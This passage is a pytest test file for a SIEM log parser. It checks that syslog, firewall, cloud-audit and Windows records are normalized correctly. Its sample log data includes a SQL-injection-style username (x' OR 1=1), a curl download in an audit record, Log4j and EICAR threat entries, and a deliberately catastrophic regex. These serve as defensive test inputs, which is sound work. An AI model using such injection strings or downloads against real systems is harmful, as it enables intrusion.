"""Every parser with its sample line, and the odd shapes that real devices send."""

import json
import time
from datetime import UTC, datetime
from ipaddress import ip_network
from typing import Any
from uuid import UUID

import pytest

from app.siem.custom import CustomParser, CustomParserDefinition
from app.siem.parsers import REGISTRY
from app.siem.parsers.base import Envelope, key_values, open_envelope, parse_time
from app.siem.pipeline import Incoming, Indicator, Pipeline, Source, split_body
from app.siem.schema import COLUMNS

NOW = datetime(2026, 12, 25, 12, tzinfo=UTC)
BATCH = UUID(int=7)


def parse(text: str | dict[str, Any], parser: str = "auto", timezone: str = "UTC",
          pipeline: Pipeline | None = None) -> dict[str, Any]:  # fmt: skip
    pipeline = pipeline or Pipeline("test")
    payload = split_body(text.encode())[0] if isinstance(text, str) else text
    item = Incoming(payload, NOW, "192.0.2.1", Source("Test source", parser, timezone))
    batch = pipeline.process([item], BATCH)
    assert len(batch.rows) == 1
    return dict(zip(COLUMNS, batch.rows[0], strict=True))


EXPECTED = {
    "aws_cloudtrail": {"action": "logon", "outcome": "success", "user": "root",
                       "src_ip": "203.0.113.45", "host": "111122223333"},
    "banking": {"action": "payment_approved", "outcome": "success", "user": "s.ahmed",
                "src_ip": "10.20.1.15", "category": "payment"},
    "card_switch": {"action": "payment_approved", "host": "switch01", "event_code": "0210"},
    "payment_message": {"action": "payment_released", "category": "payment"},
    "cef": {"action": "threat_detected", "outcome": "failure", "user": "alice", "host": "ws-017",
            "severity": "high"},
    "cisco": {"action": "connection_denied", "outcome": "failure", "src_ip": "203.0.113.45",
              "dst_ip": "10.0.1.10", "dst_port": 22, "host": "asa-edge"},
    "fortigate": {"action": "connection_allowed", "outcome": "success", "src_ip": "10.0.5.20",
                  "dst_ip": "198.51.100.23", "dst_port": 443, "host": "fgt-hq"},
    "flow": {"action": "connection_allowed", "src_ip": "10.0.5.20", "dst_port": 443,
             "protocol": "tcp", "bytes_out": 52311, "direction": "outbound"},
    "snmp_poll": {"action": "config_changed", "host": "sw-core-1", "severity": "low",
                  "event_code": "snmp_changed"},
    "snmp_trap": {"action": "logon", "outcome": "failure", "src_ip": "10.0.9.9"},
    "gcp_audit": {"action": "api_call", "outcome": "success", "user": "alice"},
    "json": {"action": "logon", "outcome": "failure", "user": "alice", "host": "crm01"},
    "leef": {"user": "alice", "src_ip": "10.0.5.20", "dst_port": 443, "outcome": "failure"},
    "linux": {"action": "logon", "outcome": "failure", "user": "admin", "host": "web01",
              "src_ip": "203.0.113.45"},
    "microsoft_cloud": {"action": "logon", "outcome": "failure", "user": "alice"},
    "mysql": {"action": "logon", "outcome": "failure", "user": "root", "src_ip": "203.0.113.45"},
    "okta": {"action": "logon", "outcome": "failure", "user": "alice"},
    "paloalto": {"action": "threat_detected", "outcome": "failure", "src_ip": "203.0.113.45",
                 "dst_port": 80, "host": "pa-3220"},
    "postgresql": {"action": "logon", "outcome": "failure", "user": "app"},
    "suricata": {"action": "threat_detected", "src_ip": "203.0.113.45", "dst_ip": "10.0.1.10"},
    "syslog": {"action": "other", "host": "app01", "parse_status": "partial"},
    "web": {"action": "web_request", "outcome": "failure", "src_ip": "203.0.113.45"},
    "windows": {"action": "logon", "outcome": "failure", "user": "alice", "src_ip": "10.0.5.20",
                "host": "dc01.corp.example"},
}  # fmt: skip


def test_every_parser_has_an_expected_result() -> None:
    assert set(EXPECTED) == set(REGISTRY)


@pytest.mark.parametrize("name", sorted(REGISTRY))
def test_sample_is_recognized_and_normalized(name: str) -> None:
    row = parse(REGISTRY[name].sample)
    assert row["source_type"] == name
    if name != "snmp_trap":  # traps have no time of their own
        assert row["timestamp"].replace(second=0, microsecond=0) == datetime(
            2026, 12, 25, 10, 15, tzinfo=UTC
        )
    assert row["raw"], "the original is always kept"
    assert {k: row[k] for k in EXPECTED[name]} == EXPECTED[name]


@pytest.mark.parametrize(
    ("line", "expected"),
    [
        ("Accepted publickey for deploy from 10.0.5.20 port 50000 ssh2",
         {"action": "logon", "outcome": "success", "user": "deploy", "src_ip": "10.0.5.20"}),
        ("Failed password for invalid user test from 2001:db8::5 port 9 ssh2",
         {"action": "logon", "outcome": "failure", "user": "test", "src_ip": "2001:db8::5"}),
        ("Invalid user x' OR 1=1 from 203.0.113.9 port 22", {"src_ip": "203.0.113.9"}),
    ],
)  # fmt: skip
def test_sshd_lines(line: str, expected: dict[str, Any]) -> None:
    row = parse(f"<38>Dec 25 10:15:00 web01 sshd[1]: {line}")
    assert {k: row[k] for k in expected} == expected


def test_sudo_and_new_accounts() -> None:
    row = parse(
        "<85>Dec 25 10:15:00 web01 sudo: deploy : TTY=pts/1 ; PWD=/ ; USER=root ; COMMAND=/bin/bash"
    )
    assert (row["action"], row["user"], row["target_user"]) == ("privilege_use", "deploy", "root")
    assert row["command_line"] == "/bin/bash"
    row = parse(
        "<86>Dec 25 10:15:00 web01 useradd[4]: new user: name=eve, UID=1009, GID=1009, home=/home/eve"
    )
    assert (row["action"], row["target_user"]) == ("account_created", "eve")


@pytest.mark.parametrize(
    ("record", "why"),
    [
        ({"EventID": 4625, "Channel": "Security", "Computer": "DC01", "EventData":
          {"TargetUserName": "alice", "IpAddress": "10.0.0.5"}}, "plain"),
        ({"winlog": {"event_id": "4625", "channel": "Security", "computer_name": "DC01",
                     "event_data": {"TargetUserName": "alice", "IpAddress": "10.0.0.5"}}}, "Winlogbeat"),
        ({"EventID": 4625, "Channel": "Security", "Hostname": "DC01", "TargetUserName": "alice",
          "IpAddress": "10.0.0.5"}, "NXLog"),
    ],
)  # fmt: skip
def test_windows_agents_with_different_shapes(record: dict[str, Any], why: str) -> None:
    row = parse(record)
    assert (row["source_type"], row["action"], row["outcome"]) == ("windows", "logon", "failure"), (
        why
    )
    assert (row["user"], row["src_ip"], row["host"]) == ("alice", "10.0.0.5", "dc01")


def test_cloud_wrappers_are_opened() -> None:
    trail = {"eventVersion": "1.09", "eventName": "StopLogging", "eventTime": "2026-12-25T10:00:00Z",
             "eventSource": "cloudtrail.amazonaws.com", "userIdentity": {"type": "Root"}}  # fmt: skip
    pipeline = Pipeline("test")
    records = split_body(json.dumps({"Records": [trail, trail]}).encode())
    batch = pipeline.process([Incoming(r, NOW, "", Source("AWS")) for r in records], BATCH)
    assert len(batch.rows) == 2
    row = dict(zip(COLUMNS, batch.rows[0], strict=True))
    assert (row["action"], row["user"]) == ("logging_disabled", "root")
    assert batch.rows[0][COLUMNS.index("event_id")] != batch.rows[1][COLUMNS.index("event_id")]


def test_broken_input_is_kept_and_never_raises() -> None:
    for text in ("\x00\x01\x02", "<999>x", "{not json", "CEF:0|a|b", "<13>", "a" * 70_000, "}{"):
        row = parse({"message": text} if text == "\x00\x01\x02" else text)
        assert row["timestamp"].tzinfo is not None
    row = parse("no format at all")
    assert (row["parse_status"], row["raw"]) == ("failed", "no format at all")


@pytest.mark.parametrize("name", sorted(REGISTRY))
def test_hostile_lines_do_not_keep_a_parser_busy(name: str) -> None:
    """One line must not hold up the collector, whatever it says."""
    sample = REGISTRY[name].sample
    slowest = 0.0
    for length in (590, 65_000):
        for start in range(0, len(sample), max(1, len(sample) // 8)):
            for filler in ("a", "1", " ", "=", "a=", "x=y ", '"', "\\", "[", "1.", ": "):
                line = sample[:start] + filler * (length // len(filler)) + sample[start:]
                began = time.process_time()
                event = parse(line[:65_536], parser=name)
                slowest = max(slowest, time.process_time() - began)
                assert event["raw"]
    assert slowest < 1


def test_a_parser_that_does_not_fit_is_reported() -> None:
    row = parse("hello world", parser="fortigate")
    assert row["parse_status"] == "failed"
    assert row["raw"] == "hello world"


@pytest.mark.parametrize(
    ("line", "host", "program", "message"),
    [
        ("<13>Dec 25 10:00:00 h1 app[5]: hi", "h1", "app", "hi"),
        ("<13>1 2026-12-25T10:00:00Z h2 app 5 ID1 - hi", "h2", "app", "hi"),
        ('<13>1 2026-12-25T10:00:00.5+06:00 h2 app 5 - [x@1 a="b\\"c"] hi', "h2", "app", "hi"),
        ("2026-12-25T10:00:00.123456+00:00 h3 app: hi", "h3", "app", "hi"),
    ],
)
def test_syslog_envelopes(line: str, host: str, program: str, message: str) -> None:
    env, rest = open_envelope(line, received_at=NOW, sender="192.0.2.1")
    assert (env.host, env.program, rest) == (host, program, message)


def test_times_without_a_zone_use_the_source_time_zone() -> None:
    row = parse("<13>Dec 25 16:15:00 h app: hi", timezone="Asia/Dhaka")
    assert row["timestamp"] == datetime(2026, 12, 25, 10, 15, tzinfo=UTC)


def test_year_is_guessed_at_new_year() -> None:
    env, _ = open_envelope(
        "<13>Dec 31 23:59:00 h app: x", received_at=datetime(2027, 1, 1, 0, 1, tzinfo=UTC)
    )
    assert env.timestamp == datetime(2026, 12, 31, 23, 59, tzinfo=UTC)


@pytest.mark.parametrize("value", [1798193700, 1798193700000, "1798193700", "2026-12-25T10:15:00Z",
                                   "2026-12-25 10:15:00", 1798193700000000000])  # fmt: skip
def test_time_formats(value: Any) -> None:
    assert parse_time(value) == datetime(2026, 12, 25, 10, 15, tzinfo=UTC)


@pytest.mark.parametrize("value", [None, "", "soon", "9" * 40, float("nan"), -5, True, {}])
def test_bad_times_give_nothing(value: Any) -> None:
    assert parse_time(value) is None


def test_key_values_with_quotes() -> None:
    assert key_values(r'a=1 b="two words" c="q\"x" d=') == {
        "a": "1",
        "b": "two words",
        "c": 'q"x',
        "d": "",
    }


# --- sources and indicators ---


def test_repeated_lines_count_as_often_as_they_happened() -> None:
    line = "<38>Jan  1 17:03:17 web01 sshd[7]: message repeated {n} times: [ Failed password for anna from 192.0.2.77 port 50022 ssh2]"
    batch = UUID(int=7)

    def rows(text: str) -> list[dict[str, Any]]:
        made = Pipeline("test").process([Incoming(text, NOW, "192.0.2.1")], batch)
        return [dict(zip(COLUMNS, r, strict=True)) for r in made.rows]

    found = rows(line.format(n=3))
    assert [(r["action"], r["outcome"], r["user"], r["host"]) for r in found] == [
        ("logon", "failure", "anna", "web01")
    ] * 3
    assert len({r["event_id"] for r in found}) == 3
    assert [r["event_id"] for r in found] == [r["event_id"] for r in rows(line.format(n=3))]
    assert all("message repeated 3 times" in r["raw"] for r in found)
    flood = rows(line.format(n=90000))
    assert (len(flood), flood[0]["fields"]["repeated"]) == (100, "90000")
    assert len(rows(line.format(n=0))) == 1
    assert len(rows("<38>Jan  1 17:03:17 web01 app: message repeated often")) == 1


def test_most_specific_network_wins() -> None:
    pipeline = Pipeline("test")
    pipeline.set_sources([
        Source("Office", networks=(ip_network("10.0.0.0/8"),)), Source("Firewall", networks=(ip_network("10.0.0.1/32"),)),
    ])  # fmt: skip
    assert [getattr(pipeline.source_for(ip), "name", None) for ip in ("10.0.0.1", "10.9.9.9", "192.0.2.1")] == [
        "Firewall", "Office", None]  # fmt: skip


def test_indicators_match_addresses_parent_domains_and_hashes() -> None:
    pipeline = Pipeline("test")
    pipeline.indicators = {
        ("ip", "198.51.100.23"): Indicator("198.51.100.23", "List", 90),
        ("domain", "bad.example"): Indicator("bad.example", "List", 80),
    }
    row = parse(REGISTRY["fortigate"].sample, pipeline=pipeline)
    assert (row["threat_indicator"], row["threat_score"]) == ("198.51.100.23", 90)
    row = parse({"message": "query", "domain": "a.b.bad.example"}, pipeline=pipeline)
    assert row["threat_indicator"] == "bad.example"
    row = parse({"message": "query", "domain": "notbad.example"}, pipeline=pipeline)
    assert row["threat_indicator"] == ""


# --- custom parsers ---


def custom(name: str = "door_system", **changes: Any) -> CustomParser:
    return CustomParser(name, CustomParserDefinition.model_validate({
        "format": "regex", "match": r"LOGIN (OK|FAIL)",
        "pattern": r"^(?P<when>\S+ \S+) LOGIN (?P<result>\w+) (?P<user>\w+) from (?P<addr>\S+)$",
        "fields": {"src_ip": "addr", "outcome": "result"},
        "constants": {"action": "logon", "category": "authentication"},
        "value_map": {"outcome": {"OK": "success", "FAIL": "failure"}},
        "timestamp_field": "when", "timestamp_format": "%d.%m.%Y %H:%M:%S", **changes,
    }))  # fmt: skip


def test_custom_parser() -> None:
    pipeline = Pipeline("test")
    pipeline.custom = {"door_system": custom()}
    row = parse("25.12.2026 10:15:00 LOGIN FAIL bob from 203.0.113.9", pipeline=pipeline)
    assert (row["source_type"], row["action"], row["outcome"]) == (
        "door_system",
        "logon",
        "failure",
    )
    assert (row["user"], row["src_ip"], row["parse_status"]) == ("bob", "203.0.113.9", "parsed")
    assert row["timestamp"] == datetime(2026, 12, 25, 10, 15, tzinfo=UTC)
    row = parse(
        "25.12.2026 LOGIN OK but a different shape", parser="door_system", pipeline=pipeline
    )
    assert row["parse_status"] == "failed"


def test_custom_parser_for_json() -> None:
    pipeline = Pipeline("test")
    pipeline.custom = {"badge": custom("badge", format="json", match="", pattern="",
                                       fields={"user": "person.name"}, value_map={},
                                       timestamp_field="", timestamp_format="")}  # fmt: skip
    row = parse('{"person": {"name": "Bob"}, "door": 4}', parser="badge", pipeline=pipeline)
    assert (row["user"], row["source_type"], row["fields"]["door"]) == ("bob", "badge", "4")


@pytest.mark.parametrize(
    ("changes", "message"),
    [
        ({"pattern": "(?P<user>["}, "not a valid RE2 expression"),
        ({"pattern": r"(?P<user>a)\1"}, "not a valid RE2 expression"),
        ({"pattern": "no groups"}, "at least one named group"),
        ({"fields": {"nonsense": "addr"}}, "unknown field nonsense"),
        ({"constants": {"action": "explode"}}, "explode is not one of"),
        ({"constants": {"source_type": "windows"}}, "unknown field source_type"),
    ],
)
def test_custom_parser_mistakes_are_explained(changes: dict[str, Any], message: str) -> None:
    with pytest.raises(ValueError, match=message):
        custom(**changes)


def test_custom_parser_cannot_hang() -> None:
    """RE2 runs in linear time, where Python's re would need years for this input."""
    pipeline = Pipeline("test")
    pipeline.custom = {"slow": custom("slow", match="", pattern=r"^(?P<user>(a+)+)$", fields={},
                                      value_map={}, timestamp_field="")}  # fmt: skip
    row = parse("a" * 5000 + "!", parser="slow", pipeline=pipeline)
    assert row["parse_status"] == "failed"


# One line of each kind that the vendor documents, with documentation addresses.
VENDOR_LINES: list[tuple[str, dict[str, Any]]] = [
    ('<166>Dec 25 2026 10:15:00 asa1 : %ASA-6-302013: Built outbound TCP connection 123 for outside:198.51.100.23/443 (198.51.100.23/443) to inside:10.0.5.20/51000 (203.0.113.1/51000)',
     {"action": 'connection_allowed', "src_ip": '10.0.5.20', "dst_ip": '198.51.100.23', "dst_port": 443}),
    ('<166>Dec 25 2026 10:15:00 asa1 : %ASA-6-302014: Teardown TCP connection 123 for outside:198.51.100.23/443 to inside:10.0.5.20/51000 duration 0:00:30 bytes 5000 TCP FINs',
     {"action": 'connection_closed', "src_ip": '10.0.5.20', "dst_ip": '198.51.100.23'}),
    ('<166>Dec 25 2026 10:15:00 asa1 : %ASA-6-605005: Login permitted from 10.0.5.20/50000 to inside:10.0.0.2/ssh for user "admin"',
     {"action": 'logon', "outcome": 'success', "user": 'admin', "src_ip": '10.0.5.20'}),
    ('<166>Dec 25 2026 10:15:00 asa1 : %ASA-6-605004: Login denied from 203.0.113.5/50000 to outside:192.0.2.2/ssh for user "admin"',
     {"action": 'logon', "outcome": 'failure', "user": 'admin', "src_ip": '203.0.113.5'}),
    ('<166>Dec 25 2026 10:15:00 asa1 : %ASA-6-113015: AAA user authentication Rejected : reason = Invalid password : local database : user = bob : user IP = 203.0.113.5',
     {"action": 'logon', "outcome": 'failure', "user": 'bob', "src_ip": '203.0.113.5'}),
    ('<166>Dec 25 2026 10:15:00 asa1 : %ASA-4-722051: Group <VPN> User <alice> IP <203.0.113.5> IPv4 Address <10.9.0.5> IPv6 address <::> assigned to session',
     {"action": 'logon', "outcome": 'success', "user": 'alice', "src_ip": '203.0.113.5'}),
    ('<189>45: sw1: Dec 25 10:15:00.123: %SEC_LOGIN-4-LOGIN_FAILED: Login failed [user: admin] [Source: 203.0.113.5] [localport: 22] [Reason: Login Authentication Failed] at 10:15:00 UTC Fri Dec 25 2026',
     {"action": 'logon', "outcome": 'failure', "user": 'admin', "src_ip": '203.0.113.5', "host": 'sw1'}),
    ('<189>46: *Dec 25 10:15:00.123: %SEC_LOGIN-5-LOGIN_SUCCESS: Login Success [user: admin] [Source: 10.0.5.20] [localport: 22] at 10:15:00 UTC Fri Dec 25 2026',
     {"action": 'logon', "outcome": 'success', "user": 'admin'}),
    ('<190>47: *Dec 25 10:15:00.123: %SEC-6-IPACCESSLOGP: list 101 denied tcp 203.0.113.5(1234) -> 10.0.1.10(23), 1 packet',
     {"action": 'connection_denied', "src_ip": '203.0.113.5', "dst_port": 23}),
    ('<189>48: *Dec 25 10:15:00.123: %SYS-5-CONFIG_I: Configured from console by admin on vty0 (10.0.5.20)',
     {"action": 'config_changed', "user": 'admin', "src_ip": '10.0.5.20'}),
    ('<187>49: *Dec 25 10:15:00.123: %LINK-3-UPDOWN: Interface GigabitEthernet0/1, changed state to down',
     {"category": 'system', "severity": 'medium'}),
    ('<189>date=2026-12-25 time=10:15:00 devname="FGT" devid="FG1" eventtime=1798193700000000000 tz="+0000" logid="0100032002" type="event" subtype="system" level="alert" logdesc="Admin login failed" user="admin" ui="ssh(203.0.113.5)" action="login" status="failed" reason="passwd_invalid" msg="Administrator admin login failed from ssh(203.0.113.5) because of invalid password" srcip=203.0.113.5',
     {"action": 'logon', "outcome": 'failure', "user": 'admin', "src_ip": '203.0.113.5'}),
    ('<189>date=2026-12-25 time=10:15:00 devname="FGT" devid="FG1" eventtime=1798193700000000000 tz="+0000" logid="0101039426" type="event" subtype="vpn" level="alert" logdesc="SSL VPN login fail" action="ssl-login-fail" tunneltype="ssl-web" remip=203.0.113.5 user="alice" msg="SSL user failed to logged in"',
     {"action": 'logon', "outcome": 'failure', "user": 'alice', "src_ip": '203.0.113.5'}),
    ('<189>date=2026-12-25 time=10:15:00 devname="FGT" devid="FG1" eventtime=1798193700000000000 tz="+0000" logid="0101039424" type="event" subtype="vpn" level="information" logdesc="SSL VPN tunnel up" action="tunnel-up" remip=203.0.113.5 user="alice" msg="SSL tunnel established"',
     {"action": 'logon', "outcome": 'success', "user": 'alice'}),
    ('<188>date=2026-12-25 time=10:15:00 devname="FGT" devid="FG1" eventtime=1798193700000000000 tz="+0000" logid="0419016384" type="utm" subtype="ips" eventtype="signature" level="alert" severity="critical" srcip=203.0.113.5 dstip=10.0.1.10 srcport=5 dstport=80 action="dropped" attack="Apache.Log4j.Error.Log.Remote.Code.Execution" msg="web_app3: Apache.Log4j"',
     {"action": 'threat_detected', "outcome": 'failure', "severity": 'critical'}),
    ('<188>date=2026-12-25 time=10:15:00 devname="FGT" devid="FG1" eventtime=1798193700000000000 tz="+0000" logid="0316013056" type="utm" subtype="webfilter" eventtype="ftgd_blk" level="warning" srcip=10.0.5.20 dstip=198.51.100.23 dstport=443 action="blocked" hostname="bad.example" url="/x" catdesc="Malicious Websites" msg="URL belongs to a denied category"',
     {"category": 'web', "action": 'connection_denied', "domain": 'bad.example'}),
    ('<188>date=2026-12-25 time=10:15:00 devname="FGT" devid="FG1" eventtime=1798193700000000000 tz="+0000" logid="0211008192" type="utm" subtype="virus" eventtype="infected" level="warning" srcip=10.0.5.20 dstip=198.51.100.23 action="blocked" virus="EICAR_TEST_FILE" filename="eicar.com" url="http://bad.example/eicar.com"',
     {"action": 'threat_detected', "rule_name": 'EICAR_TEST_FILE'}),
    ('<189>date=2026-12-25 time=10:15:00 devname="FGT" devid="FG1" eventtime=1798193700000000000 tz="+0000" logid="0000000013" type="traffic" subtype="forward" level="notice" srcip=203.0.113.5 srcport=5 dstip=10.0.1.10 dstport=3389 action="deny" policyid=0',
     {"action": 'connection_denied', "outcome": 'failure', "dst_port": 3389}),
    ('<14>Dec 25 10:15:00 PA-1 1,2026/12/25 10:15:00,001,TRAFFIC,end,2561,2026/12/25 10:15:00,10.0.5.20,198.51.100.23,203.0.113.1,198.51.100.23,Allow-Web,corp\\alice,,ssl,vsys1,trust,untrust,ae1,ae2,default,2026/12/25 10:15:00,12345,1,51000,443,1025,443,0x400053,tcp,allow,5000,2000,3000,10,2026/12/25 10:14:30,30,any,,1,0x0,10.0.0.0-10.255.255.255,Netherlands,,5,5,tcp-fin,0,0,0,0,,PA-1,from-policy',
     {"action": 'connection_allowed', "user": 'alice', "bytes_out": 2000, "bytes_in": 3000, "rule_name": 'Allow-Web'}),
    ('<14>Dec 25 10:15:00 PA-1 1,2026/12/25 10:15:00,001,SYSTEM,auth,2561,2026/12/25 10:15:00,,auth-fail,,0,0,general,medium,"failed authentication for user \'admin\'. Reason: Invalid username/password. From: 203.0.113.5.",1,0x0,0,0,0,0,,PA-1',
     {"action": 'logon', "outcome": 'failure', "user": 'admin', "src_ip": '203.0.113.5'}),
    ('<14>Dec 25 10:15:00 PA-1 1,2026/12/25 10:15:00,001,CONFIG,0,2561,2026/12/25 10:15:00,10.0.5.20,,set,admin,Web,Succeeded,config shared,1,0x0,0,0,0,0,,PA-1',
     {"action": 'config_changed', "user": 'admin'}),
    ('<86>Dec 25 10:15:00 web01 su[5]: pam_unix(su:auth): authentication failure; logname= uid=1000 euid=0 tty=pts/0 ruser=bob rhost=  user=root',
     {"category": 'authentication', "action": 'other', "outcome": 'failure', "user": 'root'}),
    ('<86>Dec 25 10:15:00 web01 login[5]: pam_unix(login:session): session opened for user bob(uid=1001) by LOGIN(uid=0)',
     {"action": 'logon', "outcome": 'success', "user": 'bob'}),
    ("<86>Dec 25 10:15:00 web01 userdel[5]: delete user 'bob'",
     {"action": 'account_deleted', "target_user": 'bob'}),
    ('<86>Dec 25 10:15:00 web01 passwd[5]: pam_unix(passwd:chauthtok): password changed for bob',
     {"action": 'password_changed', "target_user": 'bob'}),
    ('<14>Dec 25 10:15:00 web01 audit[1]: type=EXECVE msg=audit(1798193700.123:456): argc=3 a0="curl" a1="-o" a2="/tmp/x"',
     {"action": 'process_start', "process": 'curl'}),
    ('type=USER_LOGIN msg=audit(1798193700.123:457): pid=1 uid=0 auid=4294967295 ses=4294967295 msg=\'op=login acct="root" exe="/usr/sbin/sshd" hostname=203.0.113.5 addr=203.0.113.5 terminal=ssh res=failed\'',
     {"action": 'logon', "outcome": 'failure', "user": 'root', "src_ip": '203.0.113.5'}),
    ('<4>Dec 25 10:15:00 fw kernel: [123.4] IPTABLES-DROP: IN=eth0 OUT= MAC=00 SRC=203.0.113.5 DST=10.0.1.10 LEN=60 TTL=51 ID=1 DF PROTO=TCP SPT=5000 DPT=23 WINDOW=1',
     {"action": 'connection_denied', "rule_name": 'IPTABLES-DROP', "dst_port": 23}),
    ('<4>Dec 25 10:15:00 fw kernel: [123.4] [UFW BLOCK] IN=eth0 OUT= SRC=203.0.113.5 DST=10.0.1.10 PROTO=UDP SPT=5000 DPT=53',
     {"action": 'connection_denied', "rule_name": 'UFW BLOCK', "protocol": 'udp'}),
    ('<38>Dec 25 10:15:00 web01 sshd[1]: error: maximum authentication attempts exceeded for root from 203.0.113.5 port 5 ssh2 [preauth]',
     {"category": 'authentication', "action": 'other', "user": 'root', "src_ip": '203.0.113.5'}),
    ('<38>Dec 25 10:15:00 web01 sshd[1]: Disconnected from user deploy 203.0.113.5 port 5',
     {"user": 'deploy', "src_ip": '203.0.113.5'}),
    ('2026/12/25 10:15:00 [error] 12#12: *5 open() "/usr/share/nginx/html/x" failed (2: No such file or directory), client: 203.0.113.5, server: _, request: "GET /x HTTP/1.1", host: "example.com"',
     {"source_type": 'web', "outcome": 'failure', "src_ip": '203.0.113.5', "url": '/x'}),
    ('2026-12-25 10:15:00.123 UTC [55] app@shop ERROR:  permission denied for table users',
     {"category": 'database', "outcome": 'failure', "user": 'app'}),
    ('2026-12-25 10:15:00.123 UTC [55] app@shop LOG:  connection authorized: user=app database=shop',
     {"action": 'logon', "outcome": 'success', "user": 'app'}),
]  # fmt: skip


@pytest.mark.parametrize(("line", "expected"), VENDOR_LINES)
def test_vendor_lines(line: str, expected: dict[str, Any]) -> None:
    row = parse(line)
    assert row["parse_status"] == "parsed"
    assert {k: row[k] for k in expected} == expected


# Cloud, identity and Windows records.
RECORDS: dict[str, tuple[dict[str, Any], dict[str, Any]]] = {
    "aws_createuser": (
        {
            "eventVersion": "1.09",
            "eventName": "CreateUser",
            "eventTime": "2026-12-25T10:15:00Z",
            "eventSource": "iam.amazonaws.com",
            "sourceIPAddress": "203.0.113.5",
            "userIdentity": {"type": "IAMUser", "userName": "alice"},
            "recipientAccountId": "1",
            "requestParameters": {"userName": "eve"},
        },
        {
            "action": "account_created",
            "user": "alice",
            "target_user": "eve",
            "src_ip": "203.0.113.5",
        },
    ),
    "aws_denied": (
        {
            "eventVersion": "1.09",
            "eventName": "ListUsers",
            "eventTime": "2026-12-25T10:15:00Z",
            "eventSource": "iam.amazonaws.com",
            "sourceIPAddress": "203.0.113.5",
            "userIdentity": {"type": "IAMUser", "userName": "alice"},
            "recipientAccountId": "1",
            "errorCode": "AccessDenied",
        },
        {"action": "api_call", "outcome": "failure"},
    ),
    "aws_console_fail": (
        {
            "eventVersion": "1.09",
            "eventName": "ConsoleLogin",
            "eventTime": "2026-12-25T10:15:00Z",
            "eventSource": "signin.amazonaws.com",
            "sourceIPAddress": "203.0.113.5",
            "userIdentity": {"type": "IAMUser", "userName": "alice"},
            "recipientAccountId": "1",
            "responseElements": {"ConsoleLogin": "Failure"},
        },
        {"action": "logon", "outcome": "failure", "user": "alice"},
    ),
    "aws_deltrail": (
        {
            "eventVersion": "1.09",
            "eventName": "DeleteTrail",
            "eventTime": "2026-12-25T10:15:00Z",
            "eventSource": "cloudtrail.amazonaws.com",
            "sourceIPAddress": "203.0.113.5",
            "userIdentity": {"type": "IAMUser", "userName": "alice"},
            "recipientAccountId": "1",
        },
        {"action": "logging_disabled", "severity": "high"},
    ),
    "aws_attach": (
        {
            "eventVersion": "1.09",
            "eventName": "AttachUserPolicy",
            "eventTime": "2026-12-25T10:15:00Z",
            "eventSource": "iam.amazonaws.com",
            "sourceIPAddress": "203.0.113.5",
            "userIdentity": {"type": "IAMUser", "userName": "alice"},
            "recipientAccountId": "1",
            "requestParameters": {
                "userName": "eve",
                "policyArn": "arn:aws:iam::aws:policy/AdministratorAccess",
            },
        },
        {"action": "account_changed", "target_user": "eve"},
    ),
    "entra_audit": (
        {
            "time": "2026-12-25T10:15:00Z",
            "category": "AuditLogs",
            "operationName": "Add member to role",
            "properties": {
                "activityDateTime": "2026-12-25T10:15:00Z",
                "activityDisplayName": "Add member to role",
                "result": "success",
                "initiatedBy": {
                    "user": {"userPrincipalName": "admin@corp.example", "ipAddress": "203.0.113.5"}
                },
                "targetResources": [{"userPrincipalName": "eve@corp.example", "type": "User"}],
            },
        },
        {
            "action": "group_member_added",
            "user": "admin",
            "target_user": "eve",
            "severity": "medium",
        },
    ),
    "entra_adduser": (
        {
            "time": "2026-12-25T10:15:00Z",
            "category": "AuditLogs",
            "operationName": "Add user",
            "properties": {
                "activityDisplayName": "Add user",
                "result": "success",
                "initiatedBy": {"user": {"userPrincipalName": "admin@corp.example"}},
                "targetResources": [{"userPrincipalName": "eve@corp.example"}],
            },
        },
        {"action": "account_created", "target_user": "eve"},
    ),
    "azure_activity": (
        {
            "time": "2026-12-25T10:15:00Z",
            "category": "Administrative",
            "operationName": "MICROSOFT.COMPUTE/VIRTUALMACHINES/DELETE",
            "resultType": "Success",
            "callerIpAddress": "203.0.113.5",
            "caller": "alice@corp.example",
            "resourceId": "/subscriptions/x/vm1",
        },
        {
            "source_type": "microsoft_cloud",
            "action": "api_call",
            "user": "alice",
            "src_ip": "203.0.113.5",
        },
    ),
    "m365": (
        {
            "CreationTime": "2026-12-25T10:15:00",
            "Id": "1",
            "Operation": "FileDownloaded",
            "Workload": "SharePoint",
            "UserId": "alice@corp.example",
            "ClientIP": "203.0.113.5",
            "ObjectId": "https://x/y.docx",
            "ResultStatus": "Succeeded",
            "RecordType": 6,
            "OrganizationId": "o",
        },
        {"action": "api_call", "user": "alice", "event_code": "FileDownloaded"},
    ),
    "m365_fail": (
        {
            "CreationTime": "2026-12-25T10:15:00",
            "Id": "1",
            "Operation": "UserLoginFailed",
            "Workload": "AzureActiveDirectory",
            "UserId": "alice@corp.example",
            "ClientIP": "203.0.113.5",
            "ResultStatus": "Failed",
            "RecordType": 15,
            "OrganizationId": "o",
        },
        {"action": "logon", "outcome": "failure", "user": "alice"},
    ),
    "defender_alert": (
        {
            "id": "da1",
            "title": "Suspicious PowerShell",
            "severity": "high",
            "category": "Execution",
            "serviceSource": "microsoftDefenderForEndpoint",
            "createdDateTime": "2026-12-25T10:15:00Z",
            "evidence": [
                {
                    "deviceDnsName": "ws-1",
                    "@odata.type": "#microsoft.graph.security.deviceEvidence",
                },
                {
                    "userAccount": {"accountName": "alice"},
                    "@odata.type": "#microsoft.graph.security.userEvidence",
                },
            ],
        },
        {"action": "threat_detected", "severity": "high", "host": "ws-1", "user": "alice"},
    ),
    "gcp": (
        {
            "logName": "projects/p/logs/cloudaudit.googleapis.com%2Factivity",
            "timestamp": "2026-12-25T10:15:00Z",
            "severity": "NOTICE",
            "resource": {"type": "iam_role", "labels": {"project_id": "p"}},
            "protoPayload": {
                "@type": "type.googleapis.com/google.cloud.audit.AuditLog",
                "serviceName": "iam.googleapis.com",
                "methodName": "SetIamPolicy",
                "authenticationInfo": {"principalEmail": "alice@corp.example"},
                "requestMetadata": {"callerIp": "203.0.113.5"},
                "status": {"code": 7, "message": "denied"},
            },
        },
        {"action": "api_call", "outcome": "failure", "user": "alice"},
    ),
    "okta": (
        {
            "eventType": "user.lifecycle.create",
            "published": "2026-12-25T10:15:00Z",
            "severity": "INFO",
            "actor": {"alternateId": "admin@corp.example"},
            "client": {"ipAddress": "203.0.113.5"},
            "outcome": {"result": "SUCCESS"},
            "target": [{"type": "User", "alternateId": "eve@corp.example"}],
            "uuid": "1",
            "displayMessage": "Create user",
        },
        {"action": "account_created", "target_user": "eve"},
    ),
    "w4624": (
        {
